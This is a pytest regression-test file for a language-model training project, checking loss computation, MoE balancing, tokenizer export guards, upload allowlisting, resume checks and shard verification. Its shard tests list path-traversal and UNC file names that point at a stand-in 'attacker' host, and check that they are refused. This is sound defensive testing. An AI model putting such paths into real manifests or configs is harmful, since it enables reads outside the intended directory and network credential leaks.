"""Regression tests for the pre-launch review fixes (validation CE path, resume identity, emergency-save window,
argument validation, shard verification, throughput attribution, GGUF tokenizer guard, MoE balancing loss,
release isolation). CPU-only and synthetic.
"""
from __future__ import annotations

import json
import os
import sys
from pathlib import Path

import pytest
import torch
import torch.nn.functional as F

ROOT = Path(__file__).resolve().parent.parent.parent
sys.path.insert(0, str(ROOT))

import orrery.checkpointing as checkpointing  # noqa: E402
import orrery.data_pipeline as data_pipeline  # noqa: E402
import orrery.modeling_orrery as modeling_orrery  # noqa: E402
import orrery.train_lm as train_lm  # noqa: E402
from orrery.grow_model import grow_orrery  # noqa: E402
from orrery.merge_experts import merge_experts  # noqa: E402
from orrery.modeling_orrery import OrreryForCausalLM  # noqa: E402
from orrery.tests.test_training_fixes import (  # noqa: E402,F401  (run_env is a fixture)
    _only_run_dir,
    _patch_training_forward,
    _read_jsonl,
    run_env,
)

GOLDEN_PATH = Path(__file__).with_name("golden_training_steps.json")


# --------------------------------------------------------------------------------------
# Training-step golden: the loss, gradients and updates of a few CPU steps are unchanged by these fixes.
# --------------------------------------------------------------------------------------
def _golden_snapshot(run_env) -> dict:
    from safetensors.torch import load_file

    snap: dict = {}
    for opt in ("adamw", "muon"):
        out_dir = run_env["out"].parent / f"golden_{opt}"
        train_lm.main(run_env["argv"]("--out", str(out_dir), "--optimizer", opt, "--steps", "4",
                                      "--grad-accum", "2", "--eval-every", "2", "--seed", "7"))
        events = _read_jsonl(out_dir / "metrics.jsonl")
        end = [e for e in events if e["event"] == "run_end"][0]
        weights = load_file(str(Path(end["release_dir"]) / "model.safetensors"))
        snap[opt] = {
            "train_loss": [e["loss"] for e in events if e["event"] == "train"],
            "train_ce": [e["ce_loss"] for e in events if e["event"] == "train"],
            "val_loss": [e["val_loss"] for e in events if e["event"] == "eval"],
            "param_sumsq": {k: float(v.float().pow(2).sum()) for k, v in sorted(weights.items())},
        }
    return snap


def test_training_steps_match_golden(run_env):
    snap = _golden_snapshot(run_env)
    record = os.environ.get("ORRERY_RECORD_GOLDEN")
    if record:
        Path(record).write_text(json.dumps(snap, indent=1) + "\n", encoding="utf-8")
        pytest.skip("golden recorded")
    golden = json.loads(GOLDEN_PATH.read_text(encoding="utf-8"))
    for opt, want in golden.items():
        got = snap[opt]
        assert got["train_loss"] == pytest.approx(want["train_loss"], rel=1e-5, abs=1e-6)
        assert got["train_ce"] == pytest.approx(want["train_ce"], rel=1e-5, abs=1e-6)
        assert got["val_loss"] == pytest.approx(want["val_loss"], rel=1e-5, abs=1e-6)
        assert set(got["param_sumsq"]) == set(want["param_sumsq"])
        for name, ss in want["param_sumsq"].items():
            assert got["param_sumsq"][name] == pytest.approx(ss, rel=1e-5, abs=1e-9), name


# --------------------------------------------------------------------------------------
# 1. Validation takes the forward-only CE path
# --------------------------------------------------------------------------------------
def test_fused_ce_not_used_under_no_grad(monkeypatch):
    torch.manual_seed(0)
    n, d, v = 96, 16, 50
    h = torch.randn(n, d, requires_grad=True)
    w = torch.randn(v, d, requires_grad=True)
    y = torch.randint(0, v, (n,))
    y[:5] = -100
    calls = {"n": 0}

    class FakeFLCE:
        def __init__(self, ignore_index, logit_softcapping, num_chunks):
            self.softcap = logit_softcapping

        def __call__(self, hh, yy, ww):
            calls["n"] += 1
            return modeling_orrery._ce_chunk_sum(hh, ww, yy, self.softcap or 0.0) / (yy != -100).sum()

    monkeypatch.setattr(modeling_orrery, "_FLA_FLCE", FakeFLCE)
    monkeypatch.setattr(modeling_orrery, "_fused_ce_device", lambda t: True)
    monkeypatch.setattr(modeling_orrery, "_FLCE_CACHE", {})

    for softcap in (0.0, 30.0):
        calls["n"] = 0
        train_loss = modeling_orrery._chunked_lm_loss(h, w, y, chunk_size=32, softcap=softcap)
        assert calls["n"] == 1, "gradient-enabled path keeps the fused loss"
        assert train_loss.requires_grad

        calls["n"] = 0
        with torch.no_grad():
            val_loss = modeling_orrery._chunked_lm_loss(h, w, y, chunk_size=32, softcap=softcap)
        assert calls["n"] == 0, "validation must not run the fused loss (it computes backward inside its forward)"
        logits = F.linear(h.detach(), w.detach())
        if softcap > 0:
            logits = softcap * torch.tanh(logits / softcap)
        ref = F.cross_entropy(logits.float(), y, ignore_index=-100)
        assert torch.allclose(val_loss, ref, atol=1e-5, rtol=1e-5)


def test_forward_only_ce_applies_softcap_in_fp32_under_bf16_autocast():
    """Validation runs under bf16 autocast: the logits come out bf16. The softcap must be applied after upcasting
    (as FLA's kernel does), not on bf16 values, or val CE is biased upward."""
    torch.manual_seed(0)
    n, d, v, cap = 512, 32, 4096, 30.0
    h = torch.randn(n, d) * 3.0
    w = torch.randn(v, d) * 1.5
    y = torch.randint(0, v, (n,))
    with torch.no_grad(), torch.autocast("cpu", dtype=torch.bfloat16):
        got = modeling_orrery._chunked_lm_loss(h, w, y, chunk_size=128, softcap=cap)
        bf16_logits = F.linear(h, w)
    assert bf16_logits.dtype == torch.bfloat16
    logits32 = bf16_logits.float()
    ref = F.cross_entropy(cap * torch.tanh(logits32 / cap), y, reduction="sum") / n
    assert got.dtype == torch.float32
    assert abs(float(got) - float(ref)) < 1e-6, (float(got), float(ref))


def test_training_path_ce_arithmetic_is_unchanged_under_autocast():
    """The grad-enabled path keeps its original arithmetic (softcap on the autocast-dtype logits)."""
    torch.manual_seed(0)
    h = (torch.randn(64, 32) * 3.0).requires_grad_(True)
    w = (torch.randn(512, 32) * 1.5).requires_grad_(True)
    y = torch.randint(0, 512, (64,))
    with torch.autocast("cpu", dtype=torch.bfloat16):
        got = modeling_orrery._chunked_lm_loss(h, w, y, chunk_size=1024, softcap=30.0)
        logits = F.linear(h, w)
        ref = F.cross_entropy((30.0 * torch.tanh(logits / 30.0)).float(), y, reduction="sum") / 64
    assert float(got) == float(ref)


# --------------------------------------------------------------------------------------
# 8. MoE balancing loss counts every top-k assignment
# --------------------------------------------------------------------------------------
def _moe_cfg(**kw):
    from orrery.tests.test_model_correctness import make_cfg

    return make_cfg(**kw)


def test_moe_balance_loss_uses_all_topk_assignments():
    torch.manual_seed(1)
    cfg = _moe_cfg(num_experts=4, num_experts_per_tok=2, router_aux_loss_coef=0.1)
    ffn = modeling_orrery.FlexOlmoMoEFFN(cfg)
    x = torch.randn(2, 12, cfg.hidden_size)
    _, aux = ffn(x)
    flat = x.reshape(-1, cfg.hidden_size)
    probs = F.softmax(ffn.router(flat).float(), dim=-1)
    idx = torch.topk(probs, 2, dim=-1).indices
    counts = torch.bincount(idx.reshape(-1), minlength=4).float()
    f = counts / counts.sum()  # dispatch frequency over all k assignments, sums to 1
    expected = cfg.router_aux_loss_coef * 4 * (f * probs.mean(0)).sum()
    assert torch.allclose(aux, expected, atol=1e-6, rtol=1e-5)


def test_moe_balance_loss_top1_and_dense_unchanged():
    torch.manual_seed(2)
    cfg = _moe_cfg(num_experts=4, num_experts_per_tok=1, router_aux_loss_coef=0.1)
    ffn = modeling_orrery.FlexOlmoMoEFFN(cfg)
    x = torch.randn(2, 12, cfg.hidden_size)
    _, aux = ffn(x)
    flat = x.reshape(-1, cfg.hidden_size)
    probs = F.softmax(ffn.router(flat).float(), dim=-1)
    f = F.one_hot(probs.argmax(-1), 4).float().mean(0)
    assert torch.allclose(aux, 0.1 * 4 * (f * probs.mean(0)).sum(), atol=1e-6)
    dense = modeling_orrery.FlexOlmoMoEFFN(_moe_cfg(num_experts=1))
    out, none_aux = dense(x)
    assert none_aux is None and out.shape == x.shape


# --------------------------------------------------------------------------------------
# 7. GGUF export refuses tokenizers the 'gpt-2' metadata does not describe
# --------------------------------------------------------------------------------------
REAL_TOKENIZER_JSON = Path(os.environ.get("ORRERY_REAL_TOKENIZER_JSON") or "tok32k_v1/tokenizer.json")


def _tok_dir_with(tmp_path: Path, mutate) -> Path:
    from orrery.tests.tokenizer_fixture import tiny_tokenizer_dir

    src = tiny_tokenizer_dir()
    data = json.loads((src / "tokenizer.json").read_text(encoding="utf-8"))
    mutate(data)
    d = tmp_path / "tok"
    d.mkdir()
    (d / "tokenizer.json").write_text(json.dumps(data), encoding="utf-8")
    cfg = src / "tokenizer_config.json"
    if cfg.is_file():
        (d / "tokenizer_config.json").write_text(cfg.read_text(encoding="utf-8"), encoding="utf-8")
    return d


def _payload(d: Path, vocab: int):
    from orrery.export_gguf import _load_tokenizer_payload

    return _load_tokenizer_payload(d, vocab, {})


def _tiny_vocab() -> int:
    from orrery.tests.tokenizer_fixture import tiny_tokenizer_dir

    data = json.loads((tiny_tokenizer_dir() / "tokenizer.json").read_text(encoding="utf-8"))
    ids = list(data["model"]["vocab"].values()) + [t["id"] for t in data.get("added_tokens", [])]
    return max(ids) + 1


def test_gguf_tokenizer_guard_accepts_bytelevel_gpt2(tmp_path):
    d = _tok_dir_with(tmp_path, lambda t: None)
    assert _payload(d, _tiny_vocab())["tokens"]


@pytest.mark.parametrize(
    "component, mutate",
    [
        ("normalizer", lambda t: t.__setitem__("normalizer", {"type": "NFC"})),
        ("pre_tokenizer", lambda t: t.__setitem__("pre_tokenizer", {"type": "Whitespace"})),
        ("pre_tokenizer", lambda t: t.__setitem__("pre_tokenizer", None)),
        ("pre_tokenizer", lambda t: t["pre_tokenizer"].__setitem__("use_regex", False)),
        ("pre_tokenizer", lambda t: t["pre_tokenizer"].__setitem__("add_prefix_space", True)),
        ("decoder", lambda t: t.__setitem__("decoder", {"type": "Metaspace"})),
        ("decoder", lambda t: t.__setitem__("decoder", None)),
    ],
)
def test_gguf_tokenizer_guard_refuses_other_pipelines(tmp_path, component, mutate):
    d = _tok_dir_with(tmp_path, mutate)
    with pytest.raises(ValueError, match=component):
        _payload(d, _tiny_vocab())


def test_gguf_tokenizer_guard_accepts_llama3_pipeline(tmp_path):
    from orrery.tests.tokenizer_fixture import tiny_tokenizer_dir

    src = tiny_tokenizer_dir("llama3")
    d = tmp_path / "ll3"
    d.mkdir()
    (d / "tokenizer.json").write_bytes((src / "tokenizer.json").read_bytes())
    (d / "tokenizer_config.json").write_bytes((src / "tokenizer_config.json").read_bytes())
    payload = _payload(d, _tiny_vocab())
    assert payload["pre"] == "llama-bpe"
    g = tmp_path / "g"
    g.mkdir()
    assert _payload(_tok_dir_with(g, lambda t: None), _tiny_vocab())["pre"] == "gpt-2"


def _llama3_mutated(tmp_path, mutate):
    from orrery.tests.tokenizer_fixture import tiny_tokenizer_dir

    src = tiny_tokenizer_dir("llama3")
    data = json.loads((src / "tokenizer.json").read_text(encoding="utf-8"))
    mutate(data["pre_tokenizer"])
    d = tmp_path / "mut"
    d.mkdir()
    (d / "tokenizer.json").write_text(json.dumps(data), encoding="utf-8")
    (d / "tokenizer_config.json").write_bytes((src / "tokenizer_config.json").read_bytes())
    return d


@pytest.mark.parametrize(
    "mutate",
    [
        lambda p: p["pretokenizers"][0]["pattern"].__setitem__("Regex", r"\s+"),
        lambda p: p["pretokenizers"][0].__setitem__("behavior", "Removed"),
        lambda p: p["pretokenizers"][0].__setitem__("invert", True),
        lambda p: p["pretokenizers"][1].__setitem__("use_regex", True),
        lambda p: p["pretokenizers"][1].__setitem__("add_prefix_space", True),
        lambda p: p["pretokenizers"].reverse(),
    ],
)
def test_gguf_tokenizer_guard_refuses_other_llama3_variants(tmp_path, mutate):
    d = _llama3_mutated(tmp_path, mutate)
    with pytest.raises(ValueError, match="pre_tokenizer"):
        _payload(d, _tiny_vocab())


@pytest.mark.skipif(not REAL_TOKENIZER_JSON.is_file(), reason="real tok32k_v1 tokenizer not on this machine")
def test_gguf_tokenizer_guard_accepts_real_tokenizer(tmp_path):
    d = tmp_path / "real"
    d.mkdir()
    (d / "tokenizer.json").write_bytes(REAL_TOKENIZER_JSON.read_bytes())
    data = json.loads(REAL_TOKENIZER_JSON.read_text(encoding="utf-8"))
    vocab = max(list(data["model"]["vocab"].values()) + [t["id"] for t in data.get("added_tokens", [])]) + 1
    assert _payload(d, vocab)["tokens"]


# --------------------------------------------------------------------------------------
# 9b. push_to_hf uploads an explicit allowlist only
# --------------------------------------------------------------------------------------
def test_push_to_hf_uploads_only_allowlisted_files(tmp_path, monkeypatch, capsys):
    import huggingface_hub

    from orrery import push_to_hf

    rel = tmp_path / "rel"
    rel.mkdir()
    for name in ("configuration_orrery.py", "modeling_orrery.py", "tokenizer.json", "model.safetensors"):
        (rel / name).write_text("x", encoding="utf-8")
    (rel / "config.json").write_text(json.dumps({"num_experts": 1, "trunk_layer_types": ["gqa"]}))
    (rel / "README.md").write_text("---\ntags: [orrery]\n---\n# card\n", encoding="utf-8")
    (rel / "LICENSE").write_text("MIT licence text\n", encoding="utf-8")
    from orrery.tests.notice_fixture import MINIMAL_NOTICE

    (rel / "NOTICE.md").write_text(MINIMAL_NOTICE, encoding="utf-8")
    for stray in ("training_state.pt", "metrics.jsonl", ".env", "optimizer.pt"):
        (rel / stray).write_text("secret", encoding="utf-8")
    (rel / "sub").mkdir()
    (rel / "sub" / "nested.txt").write_text("secret", encoding="utf-8")

    seen: dict = {"folder": 0, "ops": None}

    class FakeApi:
        def create_repo(self, **kw):
            pass

        def upload_folder(self, **kw):
            seen["folder"] += 1

        def create_commit(self, repo_id, operations, **kw):
            seen["ops"] = sorted(op.path_in_repo for op in operations)
            return "committed"

    monkeypatch.setattr(huggingface_hub, "HfApi", FakeApi)
    push_to_hf.main(["--dir", str(rel), "--repo-id", "u/m"])
    assert seen["folder"] == 0, "the whole folder must never be uploaded"
    assert seen["ops"] == sorted(
        ["config.json", "configuration_orrery.py", "modeling_orrery.py", "model.safetensors", "tokenizer.json", "README.md",
         "LICENSE", "NOTICE.md"]
    )
    assert "Will upload exactly 8 files" in capsys.readouterr().out


# --------------------------------------------------------------------------------------
# 5. Shard verification: stable bytes, contained and distinct paths
# --------------------------------------------------------------------------------------
def _shard_data_dir(tmp_path: Path) -> Path:
    import hashlib

    import numpy as np

    n_tok = 64
    d = tmp_path / "data"
    d.mkdir(parents=True)

    def shard(name: str, seed: int) -> dict:
        arr = np.random.default_rng(seed).integers(0, 1000, size=n_tok, dtype=np.uint16)
        (d / name).write_bytes(arr.tobytes())
        return {"filename": name, "num_tokens": n_tok, "num_bytes": n_tok * 2,
                "sha256": hashlib.sha256(arr.tobytes()).hexdigest()}

    val, t0 = shard("val.bin", 0), shard("train_000.bin", 1)
    t0["doc_range"] = [2, 4]
    manifest = {
        "doc_ranges": {"tokenizer_skip": [0, 1], "val": [1, 2], "train": [2, 4]},
        "token_counts": {"val": n_tok, "train": n_tok},
        "shards": {"val": val, "train_shards": [t0]},
    }
    (d / "manifest.json").write_text(json.dumps(manifest), encoding="utf-8")
    return d


def _edit_manifest(d: Path, fn) -> None:
    m = json.loads((d / "manifest.json").read_text(encoding="utf-8"))
    fn(m)
    (d / "manifest.json").write_text(json.dumps(m), encoding="utf-8")


def test_verify_rehashes_current_bytes_when_file_changes_during_hash(tmp_path, monkeypatch):
    """The first hash read the good bytes, then the file was replaced by same-size bad bytes. Success would let
    the loader read unverified data; the current bytes must be hashed again and fail."""
    d = _shard_data_dir(tmp_path)
    real = data_pipeline.compute_file_sha256
    calls = {"n": 0}

    def swap_after_first(path):
        digest = real(path)
        calls["n"] += 1
        if Path(path).name == "train_000.bin" and calls["n"] == 2:
            p = Path(path)
            p.write_bytes(bytes(len(p.read_bytes())))  # same size, different bytes (bumps mtime)
            st = p.stat()
            os.utime(p, ns=(st.st_atime_ns, st.st_mtime_ns + 5_000_000_000))
        return digest

    monkeypatch.setattr(data_pipeline, "compute_file_sha256", swap_after_first)
    with pytest.raises(ValueError, match="SHA-256 mismatch"):
        data_pipeline.verify_manifest(d)


def test_verify_accepts_file_that_settles_after_one_change(tmp_path, monkeypatch):
    d = _shard_data_dir(tmp_path)
    real = data_pipeline.compute_file_sha256
    state = {"touched": False, "hashes": 0}

    def touch_once(path):
        digest = real(path)
        if Path(path).name == "train_000.bin":
            state["hashes"] += 1
            if not state["touched"]:
                state["touched"] = True
                st = Path(path).stat()
                os.utime(path, ns=(st.st_atime_ns, st.st_mtime_ns + 5_000_000_000))
        return digest

    monkeypatch.setattr(data_pipeline, "compute_file_sha256", touch_once)
    data_pipeline.verify_manifest(d)
    assert state["hashes"] == 2, "the shard is hashed again after its identity changed"


BS = chr(92)
UNC = BS * 2 + "attacker" + BS + "share" + BS + "x.bin"
BAD_SHARD_NAMES = [
    "../outside.bin", "sub/x.bin", "sub" + BS + "x.bin", "./val.bin", "C:" + BS + "x.bin", "C:x.bin", "/abs.bin",
    UNC, "//attacker/share/x.bin", BS * 2 + "?" + BS + "C:" + BS + "x.bin", BS * 2 + "." + BS + "C:" + BS + "x.bin",
    "..", ".",
]


@pytest.mark.parametrize("bad", BAD_SHARD_NAMES)
def test_verify_rejects_non_plain_shard_names(tmp_path, bad):
    d = _shard_data_dir(tmp_path)
    _edit_manifest(d, lambda m: m["shards"]["train_shards"][0].__setitem__("filename", bad))
    with pytest.raises(ValueError, match="plain file name"):
        data_pipeline.verify_manifest(d)


def test_verify_rejects_symlink_pointing_outside_data_dir(tmp_path):
    d = _shard_data_dir(tmp_path)
    outside = tmp_path / "outside.bin"
    outside.write_bytes((d / "train_000.bin").read_bytes())
    (d / "train_000.bin").unlink()
    try:
        os.symlink(outside, d / "train_000.bin")
    except (OSError, NotImplementedError):
        pytest.skip("symlinks unavailable")
    with pytest.raises(ValueError, match="outside the data directory"):
        data_pipeline.verify_manifest(d)


def test_alias_check_skips_filesystems_without_inode_numbers(tmp_path, monkeypatch):
    """With st_ino == 0 (some SMB shares) every file looks identical to samefile; distinct shards must still pass."""
    d = _shard_data_dir(tmp_path)

    class ZeroInode:
        def __init__(self, real):
            self._real = real
            self.st_ino = 0
            self.st_dev = 0

        def __getattr__(self, name):
            return getattr(self._real, name)

    real_stat = os.stat

    def fake_stat(path, *a, **kw):
        st = real_stat(path, *a, **kw)
        return ZeroInode(st) if str(path).endswith(".bin") else st

    monkeypatch.setattr(os, "stat", fake_stat)
    assert data_pipeline.verify_manifest(d)["shards"]["val"]["filename"] == "val.bin"


def _forbid_unc_filesystem_access(monkeypatch):
    """Fail the test if any filesystem probe is handed a path naming the attacker's host."""
    def guard(name, real):
        def wrapped(*a, **kw):
            if any("attacker" in str(x) for x in a):
                pytest.fail(f"{name} called with a UNC path: {a[0]!r}")
            return real(*a, **kw)
        return wrapped

    monkeypatch.setattr(os, "stat", guard("os.stat", os.stat))
    monkeypatch.setattr(os, "lstat", guard("os.lstat", os.lstat))
    monkeypatch.setattr(os.path, "realpath", guard("os.path.realpath", os.path.realpath))
    monkeypatch.setattr(os.path, "exists", guard("os.path.exists", os.path.exists))
    monkeypatch.setattr(os.path, "samefile", guard("os.path.samefile", os.path.samefile))
    real_is_file = Path.is_file
    monkeypatch.setattr(Path, "is_file", lambda self, *a, **k: guard("Path.is_file", real_is_file)(self, *a, **k))
    real_pstat = Path.stat
    monkeypatch.setattr(Path, "stat", lambda self, *a, **k: guard("Path.stat", real_pstat)(self, *a, **k))


@pytest.mark.parametrize("which", ["val", "train"])
@pytest.mark.parametrize("spelling", [UNC, "//attacker/share/x.bin"])
def test_unc_shard_names_are_refused_before_any_filesystem_call(tmp_path, monkeypatch, which, spelling):
    d = _shard_data_dir(tmp_path)

    def edit(m):
        target = m["shards"]["val"] if which == "val" else m["shards"]["train_shards"][0]
        target["filename"] = spelling

    _edit_manifest(d, edit)
    _forbid_unc_filesystem_access(monkeypatch)
    with pytest.raises(ValueError, match="plain file name"):
        data_pipeline.verify_manifest(d)


def test_resumable_prep_refuses_unc_val_name_before_any_filesystem_call(tmp_path, monkeypatch):
    out = tmp_path / "prep"
    out.mkdir()
    manifest = {
        "format_version": data_pipeline.MANIFEST_FORMAT_VERSION_SHARDED,
        "shards": {"val": {"filename": UNC, "num_tokens": 4, "num_bytes": 8, "sha256": "0"}, "train_shards": []},
    }
    (out / "manifest.json").write_text(json.dumps(manifest), encoding="utf-8")
    _forbid_unc_filesystem_access(monkeypatch)
    with pytest.raises(ValueError, match="plain file name"):
        data_pipeline._load_resumable_prep(out, {}, shard_tokens=4)


@pytest.mark.parametrize("tok", [UNC, "//attacker/share/tok", BS * 2 + "?" + BS + "UNC" + BS + "attacker" + BS + "t",
                                 BS * 2 + "." + BS + "attacker",
                                 BS + "??" + BS + "UNC" + BS + "attacker" + BS + "share", BS + "??" + BS + "attacker"])
def test_manifest_tokenizer_dir_unc_refused_before_any_filesystem_call(run_env, monkeypatch, tok):
    """--tokenizer-dir omitted: the manifest's tokenizer_dir is probed by _resolve_tokenizer_dir; a network or
    device path there must be refused lexically."""
    _edit_manifest(run_env["data"], lambda m: m.__setitem__("tokenizer_dir", tok))
    argv = run_env["argv"]("--steps", "2")
    i = argv.index("--tokenizer-dir")
    del argv[i:i + 2]
    _forbid_unc_filesystem_access(monkeypatch)
    with pytest.raises(ValueError, match="network or device path"):
        train_lm.main(argv)


def test_manifest_tokenizer_dir_fallback_is_announced(run_env, capsys):
    _edit_manifest(run_env["data"], lambda m: m.__setitem__("tokenizer_dir", str(run_env["tok"])))
    argv = run_env["argv"]("--steps", "2", "--save-state-every", "0")
    i = argv.index("--tokenizer-dir")
    del argv[i:i + 2]
    train_lm.main(argv)
    assert "taken from the data manifest" in capsys.readouterr().out


def test_verify_rejects_hardlink_alias_between_train_and_val(tmp_path):
    d = _shard_data_dir(tmp_path)
    (d / "train_000.bin").unlink()
    try:
        os.link(d / "val.bin", d / "train_000.bin")
    except OSError:
        pytest.skip("hard links unavailable")
    with pytest.raises(ValueError, match="same file"):
        data_pipeline.verify_manifest(d)


# --------------------------------------------------------------------------------------
# 2. Resume identity: FP8 status and the full model config
# --------------------------------------------------------------------------------------
def _install_fake_torchao(monkeypatch, convert):
    import types

    mod = types.ModuleType("torchao.float8")
    mod.Float8LinearConfig = lambda: object()
    mod.convert_to_float8_training = convert
    monkeypatch.setitem(sys.modules, "torchao", types.ModuleType("torchao"))
    monkeypatch.setitem(sys.modules, "torchao.float8", mod)


class _FakeFloat8Linear(torch.nn.Linear):
    pass


def _big_linears(n: int) -> torch.nn.Module:
    return torch.nn.Sequential(*[torch.nn.Linear(256, 256) for _ in range(n)])


def _swap(model: torch.nn.Module, indices) -> None:
    for i in indices:
        old = model[i]
        model[i] = _FakeFloat8Linear(old.in_features, old.out_features)


def test_fp8_conversion_reports_count(monkeypatch):
    model = _big_linears(3)
    _install_fake_torchao(monkeypatch, lambda m, config, module_filter_fn: _swap(m, range(3)))
    assert train_lm.maybe_enable_fp8(model) == 3


def test_fp8_partial_conversion_aborts(monkeypatch):
    model = _big_linears(3)

    def convert(m, config, module_filter_fn):
        _swap(m, [0, 1])
        raise RuntimeError("boom after two swaps")

    _install_fake_torchao(monkeypatch, convert)
    with pytest.raises(RuntimeError, match="partly FP8"):
        train_lm.maybe_enable_fp8(model)


def test_fp8_zero_eligible_modules_raises(monkeypatch):
    _install_fake_torchao(monkeypatch, lambda m, config, module_filter_fn: None)
    with pytest.raises(RuntimeError, match="no Linear layer is eligible"):
        train_lm.maybe_enable_fp8(torch.nn.Sequential(torch.nn.Linear(8, 8)))


def test_fp8_failure_before_any_swap_falls_back_to_bf16(monkeypatch, capsys):
    def convert(m, config, module_filter_fn):
        raise RuntimeError("unsupported GPU")

    _install_fake_torchao(monkeypatch, convert)
    assert train_lm.maybe_enable_fp8(_big_linears(2)) == 0
    assert "continuing in BF16" in capsys.readouterr().out


def _run_start_config(out_dir: Path) -> dict:
    return [e for e in _read_jsonl(out_dir / "metrics.jsonl") if e["event"] == "run_start"][0]["run_config"]


def test_run_config_records_fp8_status_and_model_config(run_env):
    train_lm.main(run_env["argv"]("--steps", "2", "--save-state-every", "0", "--fp8"))
    rc = _run_start_config(run_env["out"])
    assert rc["fp8"] == {"requested": True, "active": False, "converted_modules": 0}  # CPU ignores --fp8
    mc = rc["model_config"]
    for key in ("rope_theta", "rms_norm_eps", "logit_softcap", "residual_init", "attn_output_gate", "kv_short_conv",
                "embed_norm", "num_experts", "num_experts_per_tok", "router_aux_loss_coef", "mtp_steps", "mtp_loss_weight"):
        assert key in mc, key
    assert "engram_device" not in mc  # placement only


def _first_run(run_env):
    train_lm.main(run_env["argv"]("--steps", "4", "--save-state-every", "0", "--milestone-every", "4"))
    return run_env["out"] / "training_state.pt"


def _resume(run_env, state_path, *extra):
    return train_lm.main(run_env["argv"]("--steps", "4", "--save-state-every", "0", "--milestone-every", "4",
                                         "--new-run", "--resume-state", str(state_path), *extra))


def test_resume_refuses_changed_fp8_request(run_env):
    state = _first_run(run_env)
    with pytest.raises(checkpointing.ResumeMismatchError, match=r"fp8\.requested"):
        _resume(run_env, state, "--fp8")


def test_resume_refuses_changed_shape_preserving_model_setting(run_env, monkeypatch):
    state = _first_run(run_env)
    real = train_lm._build_config_from_args

    def with_rope(*a, **kw):
        cfg = real(*a, **kw)
        cfg.rope_theta = 500000.0
        return cfg

    monkeypatch.setattr(train_lm, "_build_config_from_args", with_rope)
    with pytest.raises(checkpointing.ResumeMismatchError, match=r"model_config\.rope_theta"):
        _resume(run_env, state)
    # the escape hatch still works
    assert _resume(run_env, state, "--allow-resume-mismatch")["steps_completed"] == 4


def test_resume_of_legacy_state_without_new_records_is_visible_mismatch(run_env):
    state = _first_run(run_env)
    blob = torch.load(state, map_location="cpu", weights_only=False)
    blob["extra"]["run_config"].pop("fp8")
    blob["extra"]["run_config"].pop("model_config")
    legacy = state.with_name("legacy_state.pt")
    torch.save(blob, legacy)
    with pytest.raises(checkpointing.ResumeMismatchError) as err:
        _resume(run_env, legacy)
    assert "model_config.__recorded__" in str(err.value) and "fp8.requested" in str(err.value)
    assert _resume(run_env, legacy, "--allow-resume-mismatch")["steps_completed"] == 4


# --------------------------------------------------------------------------------------
# 3. Emergency save never labels new weights with the previous step
# --------------------------------------------------------------------------------------
def test_interrupt_right_after_optimizer_step_saves_nothing_inconsistent(run_env, monkeypatch):
    """Ctrl-C lands after optimizer.step() returned (weights updated) but while the step boundary is being
    published: simulated by an interrupt in the loader-cursor snapshot taken right after the step."""
    real_state_dict = data_pipeline.PinnedShardLoader.state_dict
    calls = {"n": 0}

    def state_dict(self):
        calls["n"] += 1
        if calls["n"] == 4:  # 1 = initial boundary, 2..4 = after optimizer steps 1..3
            raise KeyboardInterrupt
        return real_state_dict(self)

    monkeypatch.setattr(data_pipeline.PinnedShardLoader, "state_dict", state_dict)
    with pytest.raises(KeyboardInterrupt):
        # --milestone-every enables saving without any periodic save before the interrupt
        train_lm.main(run_env["argv"]("--steps", "50", "--save-state-every", "0", "--milestone-every", "1000"))
    monkeypatch.setattr(data_pipeline.PinnedShardLoader, "state_dict", real_state_dict)
    assert not list(run_env["out"].rglob("*.pt")), "no state file may be written for the half-published step"
    abort = [e for e in _read_jsonl(run_env["out"] / "metrics.jsonl") if e["event"] == "abort"]
    assert abort and abort[0]["reason"] == "interrupt"


# --------------------------------------------------------------------------------------
# 4. Argument validation happens before the model is built
# --------------------------------------------------------------------------------------
@pytest.mark.parametrize(
    "flag, value",
    [
        ("--grad-accum", "0"),
        ("--grad-accum", "-1"),
        ("--num-recursions", "0"),
        ("--val-batches", "0"),
        ("--steps", "0"),
        ("--batch-size", "0"),
        ("--seq-len", "0"),
        ("--val-tokens", "0"),
        ("--eval-every", "-1"),
        ("--total-tokens", "0"),
    ],
)
def test_nonpositive_counts_fail_before_model_allocation(run_env, monkeypatch, flag, value):
    def forbidden(*a, **kw):
        raise AssertionError("model was allocated before the arguments were validated")

    monkeypatch.setattr(train_lm, "_build_config_from_args", forbidden)
    with pytest.raises(ValueError, match=flag):
        train_lm.main(run_env["argv"](flag, value))


def test_nonpositive_val_batches_rejected_in_streaming_path(monkeypatch, tmp_path):
    def forbidden(*a, **kw):
        raise AssertionError("built")

    monkeypatch.setattr(train_lm, "_build_config_from_args", forbidden)
    with pytest.raises(ValueError, match="--val-batches"):
        train_lm.main(["--val-batches", "0", "--out", str(tmp_path / "o"), "--skip-samples"])


# --------------------------------------------------------------------------------------
# 6. Eval timer starts only after the device has drained the optimizer step
# --------------------------------------------------------------------------------------
def test_eval_timer_starts_after_cuda_synchronize(monkeypatch):
    import types

    events: list[str] = []
    clock = {"t": 0.0}

    def perf_counter():
        events.append("timer")
        clock["t"] += 1.0
        return clock["t"]

    monkeypatch.setattr(train_lm, "time", types.SimpleNamespace(perf_counter=perf_counter))
    monkeypatch.setattr(torch.cuda, "synchronize", lambda device=None: events.append("sync"))
    monkeypatch.setattr(train_lm, "evaluate_val", lambda *a, **k: events.append("eval") or {"val_loss": 1.0})
    res, seconds = train_lm._timed_eval(object(), [], torch.device("cuda"))
    assert events == ["sync", "timer", "eval", "sync", "timer"]
    assert res == {"val_loss": 1.0} and seconds == 1.0


def test_eval_timer_does_not_touch_cuda_on_cpu(monkeypatch):
    def no_sync(device=None):
        pytest.fail("synchronize on CPU")

    monkeypatch.setattr(torch.cuda, "synchronize", no_sync)
    monkeypatch.setattr(train_lm, "evaluate_val", lambda *a, **k: {"val_loss": 2.0})
    assert train_lm._timed_eval(object(), [], torch.device("cpu"))[0] == {"val_loss": 2.0}


# --------------------------------------------------------------------------------------
# 9. Release isolation and publishing hygiene
# --------------------------------------------------------------------------------------
def _releases(out_dir: Path) -> list[Path]:
    return sorted(p for p in out_dir.glob("orrery-*") if (p / "training_metrics.json").is_file())


def test_two_new_run_trajectories_get_separate_releases(run_env):
    common = ("--steps", "2", "--save-state-every", "0", "--milestone-every", "2")
    train_lm.main(run_env["argv"](*common))
    train_lm.main(run_env["argv"](*common, "--new-run"))
    rels = _releases(run_env["out"])
    assert len(rels) == 2, [p.name for p in rels]
    for rel in rels:
        rid = json.loads((rel / "training_metrics.json").read_text(encoding="utf-8"))["run_id"]
        assert rel.name.endswith(rid), "each release directory is named for the run that wrote it"
